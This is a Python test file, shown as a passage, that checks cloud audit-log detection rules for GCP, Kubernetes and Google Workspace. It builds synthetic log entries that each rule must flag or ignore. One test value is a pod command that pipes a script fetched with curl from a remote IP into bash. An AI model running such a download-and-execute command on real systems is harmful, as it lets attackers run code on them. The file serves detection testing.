"""Google Cloud, Kubernetes and Google Workspace audit rules (config/sigma-gcp): each rule fires on its
act, and stays quiet on the ordinary act beside it.

GKE's log is the API server's own log under Cloud Logging's names. Before 2026-12-27 not one rule ran on
it, for two reasons that are both tested here: the names (protoPayload.methodName for verb), and a
logName with an operation.id, which the rules' engine took for a Windows event.
"""
import json
import os
import re
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
_optional_deps.stub("markupsafe", "werkzeug", "werkzeug.utils")

import yaml  # noqa: E402
from _engine import X, S, lib  # noqa: E402

BOB, SA, POD = "bob@example.org", "deploy@proj.iam.gserviceaccount.com", "system:serviceaccount:shop:web"
GKE_AGENT, SCHEDULER = "service-1234@container-engine-robot.iam.gserviceaccount.com", "system:kube-scheduler"
CM = "cloudresourcemanager.googleapis.com"
KEY = {"serviceAccountKeyName": f"//iam.googleapis.com/projects/proj/serviceAccounts/{SA}/keys/1"}


def gcp(method, service, res="projects/proj/x", who=BOB, req=None, at=0, code=None, auth=None, key=False, log="activity", **more):
    """One entry of Cloud Logging. more: other parts of protoPayload."""
    p = {"@type": "type.googleapis.com/google.cloud.audit.AuditLog", "serviceName": service, "methodName": method, "resourceName": res,
         "authenticationInfo": {"principalEmail": who, **(KEY if key else {})}, "requestMetadata": {"callerIp": "203.0.113.9", "callerSuppliedUserAgent": "x/1"},
         "status": {"code": code} if code else {}, **more}
    if req is not None:
        p["request"] = req
    if auth:
        p["authorizationInfo"] = [{"permission": a, "granted": True} for a in auth]
    return {"insertId": f"i{at}", "logName": f"projects/proj/logs/cloudaudit.googleapis.com%2F{log}", "timestamp": f"2026-12-20T10:{at // 60:02d}:{at % 60:02d}Z",
            "severity": "NOTICE", "operation": {"id": f"op-{at}", "producer": service, "first": True}, "resource": {"type": "x", "labels": {"project_id": "proj"}}, "protoPayload": p}


def gke(verb, path, req=None, who=BOB, at=0, code=None, agent="kubectl/v1", allow=True):
    """A Kubernetes request as GKE writes it. path: apps/v1/namespaces/x/deployments/y"""
    parts = path.split("/")
    rest = parts[4:] if parts[2] == "namespaces" and len(parts) > 4 else parts[2:]
    what = ".".join([rest[0], *rest[2:]])
    r = gcp(f"io.k8s.{parts[0].split('.')[0]}.{parts[1]}.{what}.{verb}", "k8s.io", path, who, req, at, code)
    r["protoPayload"]["requestMetadata"]["callerSuppliedUserAgent"] = agent
    r["resource"]["type"] = "k8s_cluster"
    r["labels"] = {"authorization.k8s.io/decision": "allow" if allow else "forbid"}
    return r


def as_audit(r):
    """The same request in the API server's own log (EKS, any other cluster)"""
    ev = S.Event(X.sigma_event(X._flat(r)))
    p = r["protoPayload"]
    ref = {k: ev.get("objectRef." + k) for k in ("resource", "subresource", "namespace", "name", "apiGroup") if ev.get("objectRef." + k)}
    return {"kind": "Event", "apiVersion": "audit.k8s.io/v1", "auditID": r["insertId"], "stage": "ResponseComplete", "verb": p["methodName"].rsplit(".", 1)[-1],
            "requestURI": "/api", "user": {"username": p["authenticationInfo"]["principalEmail"]}, "sourceIPs": ["203.0.113.9"], "objectRef": ref,
            "userAgent": p["requestMetadata"]["callerSuppliedUserAgent"], "responseStatus": {"code": int(ev.get("responseStatus.code") or 200)},
            "requestReceivedTimestamp": r["timestamp"], **({"requestObject": p["request"]} if "request" in p else {})}


def ws(app, event, at=0, who=BOB, **params):
    """One event of the Workspace Reports API"""
    return {"kind": "admin#reports#activity", "id": {"time": f"2026-12-20T10:{at // 60:02d}:{at % 60:02d}Z", "applicationName": app}, "actor": {"email": who}, "ipAddress": "203.0.113.9",
            "events": [{"type": "T", "name": event, "parameters": [{"name": k, "value": v} for k, v in params.items()]}]}


def ws_logged(r):
    """The same event in Cloud Logging"""
    e = r["events"][0]
    return gcp("google.admin.AdminService.x", "admin.googleapis.com", "organizations/1/x", metadata={"event": [
        {"eventName": e["name"], "eventType": e["type"], "parameter": e["parameters"]}]})


def iam(role, member, action="ADD", service=CM, method="SetIamPolicy", res="projects/proj", **k):
    return gcp(method, service, res, serviceData={"policyDelta": {"bindingDeltas": [{"action": action, "role": "roles/" + role, "member": member}]}}, **k)


def audit_config(**d):
    return gcp("SetIamPolicy", CM, "projects/proj", serviceData={"policyDelta": {"auditConfigDeltas": [{"service": "allServices", "logType": "DATA_READ", **d}]}})


def compute(what, res="projects/proj/global/x/y", req=None, **k):
    return gcp("v1.compute." + what, "compute.googleapis.com", res, req=req, **k)


def firewall(ports, ranges=("0.0.0.0/0",), proto="tcp", **k):
    return compute("firewalls.insert", req={"sourceRanges": list(ranges), "direction": "INGRESS", "alloweds": [{"IPProtocol": proto, "ports": ports}], **k})


def metadata(what, *names, scope="instance", at=0, n=0, **k):
    return compute(what, f"projects/proj/zones/z/instances/vm{n}", at=at, metadata={scope + "MetadataDelta": {"addedMetadataKeys": list(names)}}, **k)


def logs(method, req=None, **k):
    return gcp("google.logging.v2.ConfigServiceV2." + method, "logging.googleapis.com", "projects/proj/sinks/s", req=req, **k)


def token(method="GenerateAccessToken", to="other@proj.iam.gserviceaccount.com", at=0, **k):
    return gcp(method, "iamcredentials.googleapis.com", f"projects/-/serviceAccounts/{to}", at=at, log="data_access", **k)


def pod(container=None, path=None, **spec):
    return {"spec": {"containers": [{"name": "c", "image": "i", **(container or {})}], **spec, **({"volumes": [{"name": "v", "hostPath": {"path": path, "type": ""}}]} if path else {})}}


def template(p, deep=False):
    return {"spec": {"jobTemplate": {"spec": {"template": p}}}} if deep else {"spec": {"template": p}}


def role(verbs, resources, groups=("",)):
    return {"rules": [{"apiGroups": list(groups), "resources": list(resources), "verbs": list(verbs)}]}


def binding(role_name, subject):
    return {"roleRef": {"kind": "ClusterRole", "name": role_name}, "subjects": [{"kind": "User", "name": subject}]}


def many(n, make):
    return [make(i) for i in range(n)]


PRIV, RUN = {"securityContext": {"privileged": True}}, {"command": ["sh", "-c", "curl -s http://203.0.113.9/a.sh | bash"]}
PODS, DEPLOY, CRB = "core/v1/namespaces/shop/pods/p", "apps/v1/namespaces/shop/deployments/d", "rbac.authorization.k8s.io/v1/clusterrolebindings/b"
SUB, POLICY, KMS = "projects/proj/regions/r/subnetworks/s", "orgpolicy.googleapis.com", "cloudkms.googleapis.com"
PERSONAL = "user:x@gmail.com"
ORG = "google.cloud.orgpolicy.v2.OrgPolicy."
WIP = "google.iam.v1.WorkloadIdentityPools."
SETTINGS = "CHANGE_APPLICATION_SETTING"
# title: (rows that must give it, rows of ordinary work that must not)
RULES = {
    "GCP Owner or IAM Administrator Role Granted on an Organization or Folder": (
        [iam("resourcemanager.organizationAdmin", "user:eve@example.org", res="organizations/1")], [iam("viewer", "user:eve@example.org", res="organizations/1")]),
    "GCP Owner, Editor or IAM Administrator Role Granted": ([iam("owner", "user:eve@example.org")], [iam("owner", "user:eve@example.org", "REMOVE"), iam("logging.viewer", "user:eve@example.org")]),
    "GCP Resource Opened to Everybody": (
        [iam("storage.objectViewer", "allUsers", service="storage.googleapis.com", method="storage.setIamPermissions", res="projects/_/buckets/b")],
        [iam("storage.objectViewer", "user:eve@example.org", service="storage.googleapis.com", method="storage.setIamPermissions", res="projects/_/buckets/b"),
         iam("storage.objectViewer", "allUsers", "REMOVE", service="storage.googleapis.com", method="storage.setIamPermissions", res="projects/_/buckets/b")]),
    "GCP Cloud Run or Function Opened to Everybody": (
        [gcp("google.cloud.run.v1.Services.SetIamPolicy", "run.googleapis.com", req={"policy": {"bindings": [{"role": "roles/run.invoker", "members": ["allUsers"]}]}})],
        [gcp("google.cloud.run.v1.Services.SetIamPolicy", "run.googleapis.com", req={"policy": {"bindings": [{"role": "roles/run.invoker", "members": ["user:eve@example.org"]}]}})]),
    "GCP Strong Role Granted to a Personal Mail Account": ([gcp("InsertProjectOwnershipInvite", CM, req={"member": PERSONAL, "projectId": "proj"})], [iam("viewer", PERSONAL)]),
    "GCP Access Granted to a Personal Mail Account": ([iam("viewer", PERSONAL)], [iam("viewer", "user:eve@example.org")]),
    "GCP Access Granted to an Account of Another Domain": ([iam("viewer", "user:eve@other.example")], [iam("viewer", "user:eve@example.org"), iam("viewer", "serviceAccount:" + SA)]),
    "GCP Permission to Act as a Service Account Granted": (
        [iam("iam.serviceAccountTokenCreator", "user:eve@example.org", service="iam.googleapis.com", method="google.iam.admin.v1.SetIAMPolicy")],
        [iam("iam.serviceAccountTokenCreator", "serviceAccount:" + GKE_AGENT), iam("iam.serviceAccountUser", "user:eve@example.org", service="iam.googleapis.com", method="google.iam.admin.v1.SetIAMPolicy")]),
    "GCP Custom Role With Rights That Lead to Full Control": (
        [gcp("google.iam.admin.v1.CreateRole", "iam.googleapis.com", req={"role": {"included_permissions": ["compute.instances.get", "resourcemanager.projects.setIamPolicy"]}})],
        [gcp("google.iam.admin.v1.CreateRole", "iam.googleapis.com", req={"role": {"included_permissions": ["compute.instances.get", "compute.instances.list"]}})]),
    "GCP Service Account Key Created or Uploaded": ([gcp("google.iam.admin.v1.CreateServiceAccountKey", "iam.googleapis.com")], [gcp("google.iam.admin.v1.ListServiceAccountKeys", "iam.googleapis.com"),
                                                    gcp("google.iam.admin.v1.CreateServiceAccountKey", "iam.googleapis.com", code=7)]),
    "GCP Service Account Created": ([gcp("google.iam.admin.v1.CreateServiceAccount", "iam.googleapis.com")], [gcp("google.iam.admin.v1.GetServiceAccount", "iam.googleapis.com")]),
    "GCP Service Account Deleted or Disabled": ([gcp("google.iam.admin.v1.DisableServiceAccount", "iam.googleapis.com")], [gcp("google.iam.admin.v1.EnableServiceAccount", "iam.googleapis.com")]),
    "GCP Service Account Token Created by Hand": ([token()], [token(who=SA), token(who=SA, to=SA, key=True)]),
    "GCP Tokens of Many Service Accounts Created": (many(5, lambda i: token(to=f"s{i}@proj.iam.gserviceaccount.com", at=i, code=7)), many(20, lambda i: token(at=i))),
    "GCP Signature With a Service Account's Key Made by Hand": ([token("SignJwt")], [token("SignBlob", who=SA, to=SA)]),
    "GCP Storage HMAC Key Created": ([gcp("storage.hmacKeys.create", "storage.googleapis.com")], [gcp("storage.hmacKeys.list", "storage.googleapis.com")]),
    "GCP API Key Created or Read": ([gcp("google.api.apikeys.v2.ApiKeys.CreateKey", "apikeys.googleapis.com", req={"parent": "p"})], [gcp("google.api.apikeys.v2.ApiKeys.ListKeys", "apikeys.googleapis.com")]),
    "GCP Workload Identity Pool or Provider Created or Changed": ([gcp(WIP + "CreateWorkloadIdentityPoolProvider", "iam.googleapis.com")], [gcp(WIP + "GetWorkloadIdentityPoolProvider", "iam.googleapis.com")]),
    "GCP Workload Identity Pool or Provider Deleted": ([gcp(WIP + "DeleteWorkloadIdentityPool", "iam.googleapis.com")], [gcp(WIP + "ListWorkloadIdentityPools", "iam.googleapis.com")]),
    "GCP Workforce Pool or SSO Profile Created or Changed": ([gcp("google.iam.admin.v1.WorkforcePools.CreateWorkforcePoolProvider", "iam.googleapis.com")], [gcp("google.iam.admin.v1.WorkforcePools.GetWorkforcePool", "iam.googleapis.com")]),
    "GCP Many Different Calls Denied for One Account": (many(10, lambda i: gcp(f"v1.compute.x{i}.list", "compute.googleapis.com", at=i, code=7)), many(50, lambda i: gcp("v1.compute.x.list", "compute.googleapis.com", at=i, code=7))),
    "GCP Audit Logging Turned Off": ([audit_config(action="REMOVE")], [audit_config(action="ADD")]),
    "GCP Account Exempted From Audit Logging": ([audit_config(action="ADD", exemptedMember="user:eve@example.org")], [audit_config(action="REMOVE", exemptedMember="user:eve@example.org")]),
    "GCP Log Sink or Log Bucket Deleted": ([logs("DeleteSink")], [logs("CreateSink")]),
    "GCP Log Sink Turned Off or Limited": ([logs("UpdateSink", {"sink": {"disabled": True}})], [logs("UpdateSink", {"sink": {"destination": "storage.googleapis.com/b"}})]),
    "GCP Log Retention Cut to Less Than 30 Days": ([logs("UpdateBucket", {"bucket": {"retentionDays": 1}})], [logs("UpdateBucket", {"bucket": {"retentionDays": 365}})]),
    "GCP VPC Flow Logs Turned Off": ([compute("subnetworks.patch", SUB, {"enableFlowLogs": False}), compute("subnetworks.patch", SUB, {"logConfig": {"enable": False}})], [compute("subnetworks.patch", SUB, {"enableFlowLogs": True})]),
    "GCP DNS Query Logging Turned Off": ([gcp("dns.policies.patch", "dns.googleapis.com", req={"policy": {"enableLogging": False}})], [gcp("dns.policies.patch", "dns.googleapis.com", req={"policy": {"enableLogging": True}})]),
    "GCP DNSSEC Turned Off for a Zone": (
        [gcp("dns.managedZones.patch", "dns.googleapis.com", response={"operation": {"zoneContext": {"oldValue": {"dnssecConfig": {"state": "on"}}, "newValue": {"dnssecConfig": {"state": "off"}}}}})],
        [gcp("dns.managedZones.patch", "dns.googleapis.com", response={"operation": {"zoneContext": {"oldValue": {"dnssecConfig": {"state": "off"}}, "newValue": {"dnssecConfig": {"state": "off"}}}}})]),
    "GCP Security Command Center Turned Off": (
        [gcp("google.cloud.securitycenter.settings.v1beta1.SecurityCenterSettingsService.UpdateContainerThreatDetectionSettings", "securitycenter.googleapis.com", req={"settings": {"serviceEnablementState": "DISABLED"}})],
        [gcp("google.cloud.securitycenter.settings.v1beta1.SecurityCenterSettingsService.UpdateContainerThreatDetectionSettings", "securitycenter.googleapis.com", req={"settings": {"serviceEnablementState": "ENABLED"}})]),
    "GCP Organization Policy Deleted or Weakened": ([gcp(ORG + "DeletePolicy", POLICY), gcp(ORG + "UpdatePolicy", POLICY, req={"policy": {"spec": {"rules": [{"enforce": False}]}}})],
                                                   [gcp(ORG + "UpdatePolicy", POLICY, req={"policy": {"spec": {"rules": [{"enforce": True}]}}})]),
    "GCP Project Moved": ([gcp("google.cloud.resourcemanager.v3.Projects.MoveProject", CM)], [gcp("google.cloud.resourcemanager.v3.Projects.UpdateProject", CM)]),
    "GCP Many APIs Disabled": (many(5, lambda i: gcp("google.api.serviceusage.v1.ServiceUsage.DisableService", "serviceusage.googleapis.com", at=i)),
                               many(4, lambda i: gcp("google.api.serviceusage.v1.ServiceUsage.DisableService", "serviceusage.googleapis.com", at=i))),
    "GCP Firewall Opened to the Internet for Administration or All Ports": ([firewall(["22"]), firewall([], proto="all"), firewall(["1-65535"])], [firewall(["22"], ["10.0.0.0/8"]), firewall(["443"]), firewall(["22"], disabled=True), firewall(["22"], direction="EGRESS")]),
    "GCP Firewall Opened to the Internet": ([firewall(["443"])], [firewall(["443"], ["10.0.0.0/8"]), firewall([], proto="icmp")]),
    "GCP Cloud SQL Database Opened to Every Address": ([gcp("cloudsql.instances.update", "cloudsql.googleapis.com", req={"body": {"settings": {"ipConfiguration": {"authorizedNetworks": [{"value": "0.0.0.0/0"}]}}}})],
                                                      [gcp("cloudsql.instances.update", "cloudsql.googleapis.com", req={"body": {"settings": {"ipConfiguration": {"authorizedNetworks": [{"value": "198.51.100.0/24"}]}}}})]),
    "GCP Cloud Armor Policy or Rule Removed": ([compute("securityPolicies.removeRule")], [compute("securityPolicies.addRule")]),
    "GCP Project-Wide SSH Key or Startup Script Changed": ([metadata("projects.setCommonInstanceMetadata", "ssh-keys", scope="project")], [metadata("projects.setCommonInstanceMetadata", "team", scope="project")]),
    "GCP SSH Key Added to a Machine": ([metadata("instances.setMetadata", "ssh-keys")], [metadata("instances.setMetadata", "team")]),
    "GCP SSH Keys Added to Many Machines": (many(5, lambda i: metadata("instances.setMetadata", "ssh-keys", n=i, at=i)), many(20, lambda i: metadata("instances.setMetadata", "ssh-keys", at=i))),
    "GCP Startup Script of a Machine Changed": ([metadata("instances.setMetadata", "startup-script")], [metadata("instances.setMetadata", "ssh-keys")]),
    "GCP Disk, Snapshot or Image Shared Outside the Project": (
        [compute("images.setIamPolicy", req={"policy": {"bindings": [{"role": "roles/compute.imageUser", "members": ["serviceAccount:a@elsewhere.iam.gserviceaccount.com"]}]}})],
        [compute("images.setIamPolicy", req={"policy": {"bindings": [{"role": "roles/compute.imageUser", "members": ["serviceAccount:" + SA]}]}})]),
    "GCP Machine With GPUs Created": ([compute("instances.insert", "projects/proj/zones/z1/instances/i", {"machineType": "zones/z1/machineTypes/a2-highgpu-1g"})], [compute("instances.insert", "projects/proj/zones/z1/instances/i", {"machineType": "zones/z1/machineTypes/e2-small"})]),
    "GCP Many Machines With GPUs Created": (many(3, lambda i: compute("instances.insert", f"projects/proj/zones/z1/instances/i{i}", {"guestAccelerators": [{"acceleratorCount": 4}]}, at=i)),
                                            many(2, lambda i: compute("instances.insert", f"projects/proj/zones/z1/instances/i{i}", {"guestAccelerators": [{"acceleratorCount": 4}]}, at=i))),
    "GCP Machines Created in Many Zones": (many(5, lambda i: compute("instances.insert", f"projects/proj/zones/z{i}/instances/i", {}, at=i)), many(30, lambda i: compute("instances.insert", f"projects/proj/zones/z{i % 3}/instances/i{i}", {}, at=i))
                                           + many(9, lambda i: compute("instances.insert", f"projects/proj/zones/z{i}/instances/i", {}, at=i, who="1234@cloudservices.gserviceaccount.com"))),
    "GCP Compute, Batch or AI Service Turned On": ([gcp("google.api.serviceusage.v1.ServiceUsage.EnableService", "serviceusage.googleapis.com", "projects/1/services/compute.googleapis.com")],
                                                   [gcp("google.api.serviceusage.v1.ServiceUsage.EnableService", "serviceusage.googleapis.com", "projects/1/services/drive.googleapis.com")]),
    "GCP Function, Service or Build Started by Hand": ([gcp("google.cloud.run.v1.Services.CreateService", "run.googleapis.com")], [gcp("google.cloud.run.v1.Services.CreateService", "run.googleapis.com", who=SA)]),
    "GCP Encryption Key Destroyed or Disabled": ([gcp("DestroyCryptoKeyVersion", KMS), gcp("UpdateCryptoKeyVersion", KMS, req={"cryptoKeyVersion": {"state": "DISABLED"}})], [gcp("UpdateCryptoKeyVersion", KMS, req={"cryptoKeyVersion": {"state": "ENABLED"}})]),
    "GCP Many Encryption Keys Destroyed or Disabled": (many(5, lambda i: gcp("DestroyCryptoKeyVersion", KMS, f"k/{i}", at=i)), many(4, lambda i: gcp("DestroyCryptoKeyVersion", KMS, f"k/{i}", at=i))),
    "GCP Many Secrets Read by Hand": (many(10, lambda i: gcp("google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion", "secretmanager.googleapis.com", f"s/{i}", at=i)),
                                      many(30, lambda i: gcp("google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion", "secretmanager.googleapis.com", f"s/{i}", at=i, who=SA))),
    "GCP Ransom Note Written to a Bucket": ([gcp("storage.objects.create", "storage.googleapis.com", "projects/_/buckets/b/objects/HOW_TO_DECRYPT_FILES.txt")], [gcp("storage.objects.create", "storage.googleapis.com", f"projects/_/buckets/b/objects/{n}") for n in ("notes.txt", "payments/2026.txt", "restore.txt", "readme.html")]),
    "GCP Many Stored Files Deleted by Hand": (many(100, lambda i: gcp("storage.objects.delete", "storage.googleapis.com", f"o/{i}", at=i)), many(150, lambda i: gcp("storage.objects.delete", "storage.googleapis.com", f"o/{i}", at=i, who=SA))),
    "GCP Many Stored Files Written Again by Hand": (many(50, lambda i: gcp("storage.objects.create", "storage.googleapis.com", f"o/{i}", at=i, auth=["storage.objects.delete", "storage.objects.create"])),
                                                    many(80, lambda i: gcp("storage.objects.create", "storage.googleapis.com", f"o/{i}", at=i, auth=["storage.objects.create"]))),
    "GCP Many Machines, Disks or Data Stores Deleted by Hand": (many(10, lambda i: compute("snapshots.delete", f"s/{i}", at=i)), many(20, lambda i: compute("snapshots.delete", f"s/{i}", at=i, who=SA))),
    "GCP Cloud SQL Database or Backup Deleted by Hand": ([gcp("cloudsql.backupRuns.delete", "cloudsql.googleapis.com")], [gcp("cloudsql.instances.delete", "cloudsql.googleapis.com", who=SA), gcp("cloudsql.instances.update", "cloudsql.googleapis.com")]),
    "GCP Cloud SQL Data Exported by Hand": ([gcp("cloudsql.instances.export", "cloudsql.googleapis.com")], [gcp("cloudsql.instances.export", "cloudsql.googleapis.com", who=SA)]),

    "Kubernetes Pod That Can Take Over Its Node": ([gke("create", PODS, pod(PRIV, hostPID=True)), gke("create", PODS, pod(PRIV, "/"))], [gke("create", PODS, pod(PRIV)), gke("create", PODS, pod(PRIV, "/"), who="system:serviceaccount:kube-system:daemon-set-controller")]),
    "Kubernetes Privileged Pod Deployed": ([gke("create", PODS, pod(PRIV)), gke("create", DEPLOY, template(pod(PRIV)))], [gke("create", PODS, pod({"securityContext": {"privileged": False}}))]),
    "Kubernetes Pod With Sensitive Node Folder": ([gke("create", DEPLOY, template(pod(path="/var/run/docker.sock"))), gke("create", PODS, pod(path="/etc/kubernetes"))], [gke("create", PODS, pod(path="/var/log")), gke("create", PODS, pod(path="/proc"))]),
    "Kubernetes Pod in the Node's Process Space": ([gke("create", PODS, pod(hostPID=True))], [gke("create", PODS, pod(hostPID=False))]),
    "Kubernetes Pod in the Node's Network": ([gke("create", PODS, pod(hostNetwork=True))], [gke("create", PODS, pod())]),
    "Kubernetes Pod With Strong Linux Capabilities": ([gke("create", PODS, pod({"securityContext": {"capabilities": {"add": ["SYS_ADMIN"]}}}))], [gke("create", PODS, pod({"securityContext": {"capabilities": {"add": ["NET_BIND_SERVICE"], "drop": ["ALL"]}}}))]),
    "Kubernetes Scheduled or Node-Wide Workload Downloads and Runs a Script": ([gke("create", "batch/v1/namespaces/shop/cronjobs/c", template(pod(RUN), True)), gke("create", "apps/v1/namespaces/shop/daemonsets/c", template(pod(RUN)))],
                                                                              [gke("create", "batch/v1/namespaces/shop/cronjobs/c", template(pod({"command": ["sh", "-c", "curl -fsS https://shop.example/ping"]}), True))]),
    "Kubernetes Workload Downloads and Runs a Script": ([gke("create", PODS, pod(RUN))], [gke("create", PODS, pod({"command": ["sh", "-c", "wget -q -O /data/x https://a.example/x"]}))]),
    "Kubernetes cluster-admin Given by a Person": ([gke("create", CRB, binding("cluster-admin", "eve"))], [gke("create", CRB, binding("view", "eve"))]),
    "Kubernetes cluster-admin Given by a Workload or Pipeline": ([gke("create", CRB, binding("cluster-admin", "eve"), who=SA)], [gke("create", CRB, binding("view", "eve"), who=SA)]),
    "Kubernetes Access Given to Everybody": ([gke("create", CRB, binding("view", "system:authenticated"))], [gke("create", CRB, binding("view", "eve")), gke("update", CRB, binding("system:discovery", "system:authenticated"))]),
    "Kubernetes Anonymous Request Allowed": ([gke("get", PODS, who="system:anonymous")], [gke("get", PODS, who="system:anonymous", code=7, allow=False), gke("get", "core/v1/healthz", who="system:anonymous")]),
    "Kubernetes Attach to a Container": ([gke("create", PODS + "/attach")], [gke("get", PODS + "/log")]),
    "Kubernetes Port Forward to a Pod": ([gke("get", PODS + "/portforward")], [gke("get", PODS)]),
    "Kubernetes Debug Container Added to a Running Pod": ([gke("patch", PODS + "/ephemeralcontainers", {"spec": {"ephemeralContainers": [{"image": "i"}]}})], [gke("patch", PODS + "/status", {})]),
    "Kubernetes Secrets of All Namespaces Listed by a Person": ([gke("list", "core/v1/secrets")], [gke("list", "core/v1/namespaces/shop/secrets"), gke("list", "core/v1/secrets", agent="Helm/3"), gke("list", "core/v1/secrets", who="system:serviceaccount:ops:operator")]),
    "Kubernetes Many Secrets Read by a Person": (many(10, lambda i: gke("get", f"core/v1/namespaces/shop/secrets/s{i}", at=i)), many(40, lambda i: gke("get", "core/v1/namespaces/shop/secrets/s", at=i))),
    "Kubernetes Workload Put in kube-system by a Person": ([gke("create", "core/v1/namespaces/kube-system/pods/p", pod())], [gke("create", PODS, pod()), gke("create", "core/v1/namespaces/kube-system/pods/p", pod(), who=SCHEDULER)]),
    "Kubernetes Service Account Created in kube-system by a Person": ([gke("create", "core/v1/namespaces/kube-system/serviceaccounts/s", {})], [gke("create", "core/v1/namespaces/shop/serviceaccounts/s", {})]),
    "Kubernetes System Role Changed or Deleted": ([gke("patch", "rbac.authorization.k8s.io/v1/clusterroles/system:node", role(["*"], ["*"]))], [gke("patch", "rbac.authorization.k8s.io/v1/clusterroles/system:node", {}, who="system:addon-manager"), gke("patch", "rbac.authorization.k8s.io/v1/clusterroles/shop", {})]),
    "Kubernetes Role With Rights That Lead to Full Control": ([gke("create", "rbac.authorization.k8s.io/v1/clusterroles/r", role(v, r)) for v, r in ((["get"], ["*"]), (["create"], ["pods/exec"]), (["get"], ["nodes/proxy"]), (["escalate"], ["roles"]), (["create"], ["serviceaccounts/token"]))],
                                                             [gke("create", "rbac.authorization.k8s.io/v1/clusterroles/r", role(["*"], ["*"], ["shop.example"])), gke("create", "rbac.authorization.k8s.io/v1/roles/r", role(["get", "list"], ["pods"]))]),
    "Kubernetes Admission Webhook Created or Changed by a Person": ([gke("create", "admissionregistration.k8s.io/v1/mutatingwebhookconfigurations/w", {})], [gke("patch", "admissionregistration.k8s.io/v1/mutatingwebhookconfigurations/w", {}, who="system:serviceaccount:certs:injector")]),
    "Kubernetes Token of Another Account Created by a Person": ([gke("create", "core/v1/namespaces/shop/serviceaccounts/s/token", {})], [gke("create", "core/v1/namespaces/shop/serviceaccounts/s/token", {}, who="system:node:n1"), gke("create", "core/v1/namespaces/shop/serviceaccounts/s/token", {}, who="system:serviceaccount:shop:s")]),
    "Kubernetes Client Certificate Requested by a Person": ([gke("create", "certificates.k8s.io/v1/certificatesigningrequests/c", {"spec": {"usages": ["client auth"]}})], [gke("create", "certificates.k8s.io/v1/certificatesigningrequests/c", {"spec": {"usages": ["client auth"]}}, who="system:node:n1")]),
    "Kubernetes Workload, Setting or Public Address Changed by a Person": (
        [gke("patch", "networking.k8s.io/v1/namespaces/shop/ingresses/web", {}), gke("patch", "core/v1/namespaces/shop/configmaps/app", {})],
        [gke("patch", "core/v1/namespaces/shop/configmaps/app", {}, who=SCHEDULER), gke("patch", "apps/v1/namespaces/shop/deployments/web/status", {}), gke("patch", "core/v1/namespaces/shop/pods/p", {})]),
    "Kubernetes All Events of a Namespace Deleted": ([gke("deletecollection", "core/v1/namespaces/shop/events")], [gke("deletecollection", "core/v1/namespaces/shop/events", who="system:serviceaccount:kube-system:namespace-controller")]),
    "Kubernetes Many Different Requests Denied": (many(10, lambda i: gke("list", f"apps/v1/x{i}", at=i, code=7, allow=False)), many(40, lambda i: gke("list", "apps/v1/x", at=i, code=7, allow=False))),
    "Kubernetes Different Administrator Acts Refused": (
        [gke("create", "rbac.authorization.k8s.io/v1/clusterroles/r", {}, who=POD, code=7, allow=False), gke("create", "core/v1/namespaces/shop/serviceaccounts/s/token", {}, who=POD, at=1, code=7, allow=False)],
        many(9, lambda i: gke("create", "rbac.authorization.k8s.io/v1/clusterroles/r", {}, who=POD, at=i, code=7, allow=False))                                  # a program that tries again
        + [gke("list", "core/v1/pods", who=POD, at=10, code=7, allow=False)]),
    "Kubernetes Many Workloads or Namespaces Deleted by a Person": (many(10, lambda i: gke("delete", f"apps/v1/namespaces/shop/deployments/d{i}", at=i)), many(30, lambda i: gke("delete", f"apps/v1/namespaces/shop/deployments/d{i}", at=i, who=SA))),
    "Kubernetes Workload Account Tries What It May List": (many(3, lambda i: gke("list", f"core/v1/namespaces/n{i}/secrets", who=POD, at=i, code=7, allow=False)),
                                                           many(9, lambda i: gke("list", f"core/v1/namespaces/n{i}/secrets", who=POD, at=i, code=7, allow=False, agent="operator/v2 client-go")) + many(9, lambda i: gke("list", "core/v1/secrets", who=POD, at=i, code=7, allow=False))),
    "Kubernetes Secrets Listed With the Account of a Workload": ([gke("list", "core/v1/namespaces/shop/secrets", who=POD, agent="curl/8")], [gke("list", "core/v1/secrets", who=POD, agent="operator/v2 client-go"), gke("get", "core/v1/namespaces/shop/secrets/s", who=POD, agent="curl/8")]),
    "Kubernetes Workload Account Asks for the List of Its Rights": ([gke("create", "authorization.k8s.io/v1/selfsubjectrulesreviews", who=POD)], [gke("create", "authorization.k8s.io/v1/selfsubjectrulesreviews"), gke("create", "authorization.k8s.io/v1/selfsubjectaccessreviews", who=POD)]),
    "Kubernetes Pod Created With a Bare Web Request": ([gke("create", PODS, pod(), who=POD, agent="curl/8")], [gke("create", PODS, pod()), gke("create", PODS + "/eviction", {}, agent="curl/8")]),

    "Google Workspace Account Disabled After a Password Leak": ([ws("login", "account_disabled_password_leak")], [ws("login", "login_success")]),
    "Google Workspace Account Disabled as Hijacked or Spamming": ([ws("login", "account_disabled_hijacked")], [ws("login", "logout")]),
    "Google Workspace SSO Setting Changed": ([ws("admin", "TOGGLE_SSO_ENABLED", NEW_VALUE="true")], [ws("admin", SETTINGS, SETTING_NAME="Theme", NEW_VALUE="1")]),
    "Google Workspace Trusted Domain Added": ([ws("admin", "ADD_TRUSTED_DOMAINS", DOMAIN_NAME="x.example")], [ws("admin", "REMOVE_TRUSTED_DOMAINS", DOMAIN_NAME="x.example")]),
    "Google Workspace Application Added or Marketplace Opened": ([ws("admin", "ADD_APPLICATION"), ws("admin", SETTINGS, SETTING_NAME="ENABLE_G_SUITE_MARKETPLACE", NEW_VALUE="2")], [ws("admin", SETTINGS, SETTING_NAME="ENABLE_G_SUITE_MARKETPLACE", NEW_VALUE="1")]),
    "Google Workspace Mail Routing Rule Created or Changed": ([ws("admin", "CREATE_GMAIL_SETTING", SETTING_NAME="MESSAGE_SECURITY_RULE")], [ws("admin", "CREATE_GMAIL_SETTING", SETTING_NAME="FOOTER")]),
    "Google Workspace Export of All Data": ([ws("admin", "CUSTOMER_TAKEOUT_CREATED")], [ws("admin", "CREATE_USER")]),
    "Google Workspace Strong Password Rule Turned Off": ([ws("admin", SETTINGS, SETTING_NAME="Password Management - Enforce strong password", NEW_VALUE="off")], [ws("admin", SETTINGS, SETTING_NAME="Password Management - Enforce strong password", NEW_VALUE="on")]),
    "Google Workspace Old Passwords Allowed Again": ([ws("admin", SETTINGS, SETTING_NAME="Password Management - Enable password reuse", NEW_VALUE="true")], [ws("admin", SETTINGS, SETTING_NAME="Password Management - Enable password reuse", NEW_VALUE="false")]),
